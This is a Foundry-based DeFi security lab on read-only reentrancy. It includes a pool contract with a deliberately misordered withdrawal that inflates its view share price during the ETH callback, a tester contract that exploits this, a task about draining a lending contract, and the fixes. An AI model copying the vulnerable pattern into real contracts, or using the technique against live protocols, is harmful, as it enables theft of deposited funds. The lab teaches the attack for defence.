---
title: "Lab W3-05: Read-Only Reentrancy Across Composable DeFi Protocols"
linkTitle: "Lab W3-05: Read-Only Reentrancy"
weight: 95
description: "Hands-on DeFi security lab: reproduce read-only reentrancy where a consumer protocol reads an inflated view share price during an ETH withdrawal callback, then verify CEI and lock-check fixes."
category: "Web3 Security"
tags:
  - "web3"
  - "lab"
  - "defi"
  - "read-only-reentrancy"
  - "composability"
  - "foundry"
---

## 1. Lab ID and Title

- **Lab ID:** `W3-05`
- **Title:** Read-Only Reentrancy Across Composable DeFi Protocols
- **Study Area:** [03. DeFi Security](/web3/defi-security/)

## 2. Difficulty

Advanced

## 3. Estimated Duration

60 minutes

## 4. Learning Objectives

1. Understand why a `nonReentrant` modifier on a liquidity pool does **not** protect external protocols calling a `view` function (`STATICCALL`).
2. Reproduce a 2× share-price inflation during a pool's ETH payout callback in Foundry.
3. Verify both upstream remediation (**strict CEI** before the external call) and downstream remediation (**explicit lock-state verification**).

## 5. Prerequisites

- Read [03. DeFi Reentrancy & Economic Attacks](/web3/defi-security/03-defi-reentrancy-and-economic-attacks/) and complete [Lab W3-02](/web3/smart-contract-auditing/lab-02-reentrancy-and-access-control-audit/).
- Working Foundry (`forge`) installation.

## 6. Lab Environment

- **Toolchain:** Foundry (`forge` v1.10.1, Solc 0.8.x).
- **Network:** Isolated local EVM inside `forge test`.
- **Target Scope:** Educational `ReserveTrackedPool` and `ReserveConsumer` contracts.

## 7. Scenario

A yield pool (`ReserveTrackedPool`) tracks LP shares and ETH liquidity via an internal `ethReserve` variable and exposes `getSharePrice()` (`view`). A downstream lending protocol (`ReserveConsumer`) prices LP token collateral by calling `pool.getSharePrice()`. Although `ReserveTrackedPool.withdrawVulnerable()` has a `nonReentrant` modifier, it burns `totalShares` **before** sending ETH and decrements `ethReserve` **after** the ETH transfer. During the ETH `receive()` callback, `getSharePrice()` transiently doubles from `1.0 ETH` to `2.0 ETH`.

## 8. Technical Background

- Before withdrawal: Honest LP holds `10` shares, test actor deposits `10 ETH` → `totalShares = 20`, `ethReserve = 20 ETH` → `getSharePrice() = 1.0 ETH`.
- Inside `withdrawVulnerable(10 ether)`: `totalShares` drops to `10` while `ethReserve` is still `20 ETH`.
- When `msg.sender.call{value: 10 ether}("")` fires `receive()`, the actor calls `consumer.readPriceNaive()`, which executes `STATICCALL pool.getSharePrice()` and observes `(20e18 * 1e18) / 10e18 = 2.0 ETH`!

## 9. Step-by-Step Instructions

### Step 1: Initialize the Lab Workspace & Create `test/Lab05ReadOnly.t.sol`

Create an isolated Foundry project (`forge init` automatically creates `src/`, `test/`, `lib/forge-std/`, and `foundry.toml`):

```bash
mkdir -p ~/web3-labs/lab-w3-05 && cd ~/web3-labs/lab-w3-05
forge init --no-git --force .
```

Now create `~/web3-labs/lab-w3-05/test/Lab05ReadOnly.t.sol` inside the generated `test/` folder:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

contract ReserveTrackedPool {
    uint256 public totalShares;
    uint256 public ethReserve;
    mapping(address => uint256) public shares;
    bool public locked;

    modifier nonReentrant() {
        require(!locked, "Locked");
        locked = true;
        _;
        locked = false;
    }

    function deposit() external payable nonReentrant {
        uint256 minted = totalShares == 0
            ? msg.value
            : (msg.value * totalShares) / ethReserve;
        shares[msg.sender] += minted;
        totalShares += minted;
        ethReserve += msg.value;
    }

    function getSharePrice() public view returns (uint256) {
        if (totalShares == 0) return 1e18;
        return (ethReserve * 1e18) / totalShares;
    }

    // Bug: totalShares updated BEFORE callback, ethReserve updated AFTER callback
    function withdrawVulnerable(uint256 shareAmt) external nonReentrant {
        require(shares[msg.sender] >= shareAmt && shareAmt > 0, "Invalid");
        uint256 ethOut = (shareAmt * ethReserve) / totalShares;
        shares[msg.sender] -= shareAmt;
        totalShares -= shareAmt;
        (bool ok, ) = msg.sender.call{value: ethOut}("");
        require(ok, "Transfer failed");
        ethReserve -= ethOut;
    }

    // Fix: Strict CEI updates BOTH totalShares and ethReserve before callback
    function withdrawSecure(uint256 shareAmt) external nonReentrant {
        require(shares[msg.sender] >= shareAmt && shareAmt > 0, "Invalid");
        uint256 ethOut = (shareAmt * ethReserve) / totalShares;
        shares[msg.sender] -= shareAmt;
        totalShares -= shareAmt;
        ethReserve -= ethOut;
        (bool ok, ) = msg.sender.call{value: ethOut}("");
        require(ok, "Transfer failed");
    }
}

contract ReserveConsumer {
    ReserveTrackedPool public immutable pool;
    uint256 public observedPrice;

    constructor(ReserveTrackedPool _pool) {
        pool = _pool;
    }

    function readPriceNaive() external {
        observedPrice = pool.getSharePrice();
    }

    function readPriceSafe() external {
        require(!pool.locked(), "Pool locked: read-only reentrancy blocked");
        observedPrice = pool.getSharePrice();
    }
}

contract ReadOnlyReentrancyTester {
    ReserveTrackedPool public immutable pool;
    ReserveConsumer public immutable consumer;
    bool public callSafe;

    constructor(ReserveTrackedPool _pool, ReserveConsumer _consumer) {
        pool = _pool;
        consumer = _consumer;
    }

    function run(bool useSecureWithdraw, bool _callSafe) external payable {
        callSafe = _callSafe;
        pool.deposit{value: msg.value}();
        if (useSecureWithdraw) {
            pool.withdrawSecure(msg.value);
        } else {
            pool.withdrawVulnerable(msg.value);
        }
    }

    receive() external payable {
        if (callSafe) {
            consumer.readPriceSafe();
        } else {
            consumer.readPriceNaive();
        }
    }
}

contract Lab05ReadOnlyTest is Test {
    ReserveTrackedPool pool;
    ReserveConsumer consumer;
    ReadOnlyReentrancyTester tester;

    function setUp() public {
        pool = new ReserveTrackedPool();
        consumer = new ReserveConsumer(pool);
        tester = new ReadOnlyReentrancyTester(pool, consumer);

        vm.deal(address(0x1111), 10 ether);
        vm.prank(address(0x1111));
        pool.deposit{value: 10 ether}();
        assertEq(pool.getSharePrice(), 1 ether);
    }

    function test_ReadOnlyReentrancyInflatesObservedPrice() public {
        vm.deal(address(this), 10 ether);
        tester.run{value: 10 ether}(false, false);
        assertEq(consumer.observedPrice(), 2 ether);
        assertEq(pool.getSharePrice(), 1 ether);
    }

    function test_StrictCEIRemovesPriceDistortion() public {
        vm.deal(address(this), 10 ether);
        tester.run{value: 10 ether}(true, false);
        assertEq(consumer.observedPrice(), 1 ether);
    }

    function test_ConsumerLockCheckRevertsDuringCallback() public {
        vm.deal(address(this), 10 ether);
        vm.expectRevert("Transfer failed");
        tester.run{value: 10 ether}(false, true);
    }
}
```

### Step 2: Run Foundry Tests

```bash
forge test --match-path test/Lab05ReadOnly.t.sol -vvvv
```

## 10. Practical Tasks

1. Increase the actor's temporary deposit from `10 ether` to `90 ether` (simulating a flash-loaned deposit/withdrawal) and observe the observed share price jump from `1 ether` to `10 ether`.
2. Add an actual `borrow()` function to `ReserveConsumer` funded with mock stablecoins and verify how inflated LP valuation allows draining the lending contract.
3. Inspect the `-vvvv` trace to confirm `getSharePrice()` is invoked via `[staticcall]`.

## 11. Expected Output

Observed output from executing `Lab05ReadOnly.t.sol` locally with Foundry v1.10.1:

```text
Ran 3 tests for test/Lab05ReadOnly.t.sol:Lab05ReadOnlyTest
[PASS] test_ConsumerLockCheckRevertsDuringCallback() (gas: 161009)
[PASS] test_ReadOnlyReentrancyInflatesObservedPrice() (gas: 149154)
[PASS] test_StrictCEIRemovesPriceDistortion() (gas: 138810)
Suite result: ok. 3 passed; 0 failed; 0 skipped
```

## 12. Analysis Questions

1. Why could the `nonReentrant` modifier on `ReserveTrackedPool` not prevent `ReserveConsumer` from observing `2 ether`?
2. If you are auditing a **downstream lending protocol** integrating an already-deployed immutable third-party AMM that does NOT expose a `public locked` getter, how can your protocol still check whether the upstream pool is locked? *(Hint: calling a zero-amount state-mutating `nonReentrant` function such as `remove_liquidity([0, 0], 0)`.)*
3. Why did `test_ConsumerLockCheckRevertsDuringCallback()` revert with `"Transfer failed"` instead of `"Pool locked"`?

## 13. Remediation

- **Upstream Pool Authors:** Complete **all** state updates (`shares`, `totalShares`, `ethReserve`, virtual price inputs) strictly before any ETH transfer or untrusted token callback, AND expose a public `reentrancyGuardEntered()` view getter (or EIP-1153 transient lock status).
- **Downstream Consumer Auditors:** Whenever consuming on-chain share/LP `view` prices from external ETH/ERC-777/ERC-1155 pools, verify lock status before valuing collateral or executing liquidations.

## 14. References

- ChainSecurity Curve LP Read-Only Reentrancy Post-Mortem — [https://www.chainsecurity.com/blog/curve-lp-oracle-manipulation-post-mortem](https://www.chainsecurity.com/blog/curve-lp-oracle-manipulation-post-mortem)
- OpenZeppelin `ReentrancyGuard` (`_reentrancyGuardEntered`) — [https://docs.openzeppelin.com/contracts/5.x/api/utils#ReentrancyGuard](https://docs.openzeppelin.com/contracts/5.x/api/utils#ReentrancyGuard)
- EIP-1153 Transient Storage — [https://eips.ethereum.org/EIPS/eip-1153](https://eips.ethereum.org/EIPS/eip-1153)
